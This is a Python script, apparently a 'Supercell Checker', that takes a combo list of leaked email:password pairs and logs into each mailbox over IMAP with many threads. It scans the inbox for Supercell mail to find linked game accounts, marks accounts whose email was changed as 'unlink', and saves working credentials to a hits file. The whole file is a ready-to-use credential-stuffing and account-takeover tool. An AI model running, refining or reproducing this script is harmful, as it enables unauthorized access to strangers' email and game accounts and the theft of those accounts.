import imaplib, email, sys, re, time, threading, os
from concurrent.futures import ThreadPoolExecutor
from colorama import Fore, Style, init as colorama_init

colorama_init(autoreset=True)

ASCII_ART = '''
 ███████╗██╗   ██╗██████╗ ███████╗██████╗  ██████╗███████╗██╗     ██╗     
 ██╔════╝██║   ██║██╔══██╗██╔════╝██╔══██╗██╔════╝██╔════╝██║     ██║     
 ███████╗██║   ██║██████╔╝█████╗  ██████╔╝██║     █████╗  ██║     ██║     
 ╚════██║██║   ██║██╔═══╝ ██╔══╝  ██╔══██╗██║     ██╔══╝  ██║     ██║     
 ███████║╚██████╔╝██║     ███████╗██║  ██║╚██████╗███████╗███████╗███████╗
 ╚══════╝ ╚═════╝ ╚═╝     ╚══════╝╚═╝  ╚═╝ ╚═════╝╚══════╝╚══════╝╚══════╝
  ██████╗██╗  ██╗███████╗ ██████╗██╗  ██╗███████╗██████╗                  
 ██╔════╝██║  ██║██╔════╝██╔════╝██║ ██╔╝██╔════╝██╔══██╗                 
 ██║     ███████║█████╗  ██║     █████╔╝ █████╗  ██████╔╝                 
 ██║     ██╔══██║██╔══╝  ██║     ██╔═██╗ ██╔══╝  ██╔══██╗                 
 ╚██████╗██║  ██║███████╗╚██████╗██║  ██╗███████╗██║  ██║                 
  ╚═════╝╚═╝  ╚═╝╚══════╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝                 
'''
SUBTITLE = "    Made with ♥ By Yashvir Gaming | Telegram: https://t.me/therealyashvirgamingbot\n"

def print_art():
    colors = [Fore.CYAN, Fore.YELLOW, Fore.GREEN, Fore.MAGENTA, Fore.BLUE, Fore.RED]
    lines = ASCII_ART.strip('\n').split('\n')
    for i, line in enumerate(lines):
        color = colors[i % len(colors)]
        print(color + line.center(100))
    print(Fore.WHITE + SUBTITLE.center(100))
    print('-' * 100)

def dragdrop_input(msg):
    print(msg)
    s = input("  > ").strip('" ')
    while not s or not os.path.isfile(s):
        print(Fore.RED + "File not found. Drag & drop again:")
        s = input("  > ").strip('" ')
    return s

def imap_server_from_email(email_addr):
    domain = email_addr.split('@')[1]
    return f"imap.{domain}"

def main():
    print_art()
    combo_file = dragdrop_input(Fore.YELLOW + "Drag & drop your combo .txt file and press Enter:" + Style.RESET_ALL)
    worker_count = input(Fore.YELLOW + "Threads (default 200): " + Style.RESET_ALL)
    try:
        worker_count = int(worker_count)
        if worker_count < 1 or worker_count > 500:
            worker_count = 200
    except:
        worker_count = 200

    games_capture = {game: 0 for game in ["Clash Royale", "Clash of Clans", "Hay Day", "Squad Busters", "Brawl Stars"]}
    unlink_keywords = [
        "email address changed", "email adresse geändert", "adresse email modifiée",
        "cambio de dirección de correo", "メールアドレスが変更されました", "変更されたメールアドレス",
        "adresse e-mail changée", "メールアドレス変更", "adresa e-pošte je promijenjena",
        "домен почты изменен", "dirección de correo electrónico cambiada", "email адрес изменен",
        "adresse email changée", "cambiato indirizzo email", "e-posti aadress on muutunud",
        "adresa e-mail promijenjena", "correo electrónico cambiado", "adresa электронной почты изменена",
        "email id変更されました", "πολλαπλή διεύθυνση ηλεκτρονικού ταχυδρομείου άλλαξε",
        "คำแนะนำอีเมล์ถูกเปลี่ยน", "أن تغيير البريد الإلكتروني", "adresse email modifié",
        "correo de dirección cambiado", "cambio dirección correo", "Εχει αλλάξει η διεύθυνση ηλεκτρονικού ταχυδρομείου",
        "الإيميل تم تغييره", "電子郵件地址更改", "メールアドレスが変更されました", "تم تغي"
    ]
    search_email = "noreply@id.supercell.com"
    stats = {"hits": 0, "bad": 0, "unlink": 0}
    lock = threading.Lock()
    results_file = "Supercell-Hits.txt"

    def update_stats():
        while True:
            os.system('cls' if os.name == 'nt' else 'clear')
            print_art()
            print(Fore.GREEN + f"Hits: {stats['hits']}".center(100))
            print(Fore.RED + f"Bad: {stats['bad']}".center(100))
            print(Fore.YELLOW + f"Unlink: {stats['unlink']}".center(100))
            print('-' * 100)
            for game, count in games_capture.items():
                print(Fore.CYAN + f"[∎] {game}: {count}".center(100))
            print('-' * 100)
            time.sleep(1)

    def check_login(combo):
        try:
            email_addr, password = combo.strip().split(":", 1)
        except ValueError:
            with lock:
                stats["bad"] += 1
            return
        try:
            imap_server = imap_server_from_email(email_addr)
            mail = imaplib.IMAP4_SSL(imap_server)
            mail.login(email_addr, password)
            mail.select("INBOX")
            result, data = mail.search(None, f'FROM "{search_email}"')
            email_ids = data[0].split()
            linked_games = set()
            is_unlink = False
            is_hit = False
            for e_id in email_ids:
                result, msg_data = mail.fetch(e_id, "(RFC822)")
                raw_email = msg_data[0][1]
                msg = email.message_from_bytes(raw_email)
                subject = msg["Subject"] or ""
                body = ""
                if msg.is_multipart():
                    for part in msg.walk():
                        if part.get_content_type() == "text/plain":
                            body += part.get_payload(decode=True).decode(errors="ignore")
                else:
                    body = msg.get_payload(decode=True).decode(errors="ignore")
                for keyword in unlink_keywords:
                    if re.search(keyword, subject, re.IGNORECASE) or re.search(keyword, body, re.IGNORECASE):
                        is_unlink = True
                        break
                if search_email in subject or search_email in body:
                    is_hit = True
                for game in games_capture.keys():
                    if game in subject or game in body:
                        linked_games.add(game)
            with lock:
                if is_unlink:
                    stats["unlink"] += 1
                    print(Fore.YELLOW + f"[UNLINK] {email_addr}:{password}")
                elif is_hit or linked_games:
                    stats["hits"] += 1
                    for game in linked_games:
                        games_capture[game] += 1
                    print(Fore.GREEN + f"[HIT] {email_addr}:{password} | Linked: {list(linked_games)}")
                    with open(results_file, "a", encoding="utf-8") as f:
                        f.write(f"{email_addr}:{password} | Linked = {list(linked_games)}\n")
                else:
                    stats["bad"] += 1
                    print(Fore.RED + f"[BAD] {email_addr}:{password}")
            mail.logout()
        except Exception:
            with lock:
                stats["bad"] += 1
                print(Fore.RED + f"[BAD] {email_addr}:{password}")

    with open(combo_file, "r", encoding="utf-8", errors="ignore") as f:
        combo_list = [line.strip() for line in f if ":" in line]
    threading.Thread(target=update_stats, daemon=True).start()
    with ThreadPoolExecutor(max_workers=worker_count) as executor:
        executor.map(check_login, combo_list)
    print(Fore.MAGENTA + "\nDone! Hits saved in Supercell-Hits.txt\n" + Style.RESET_ALL)

if __name__ == "__main__":
    main()
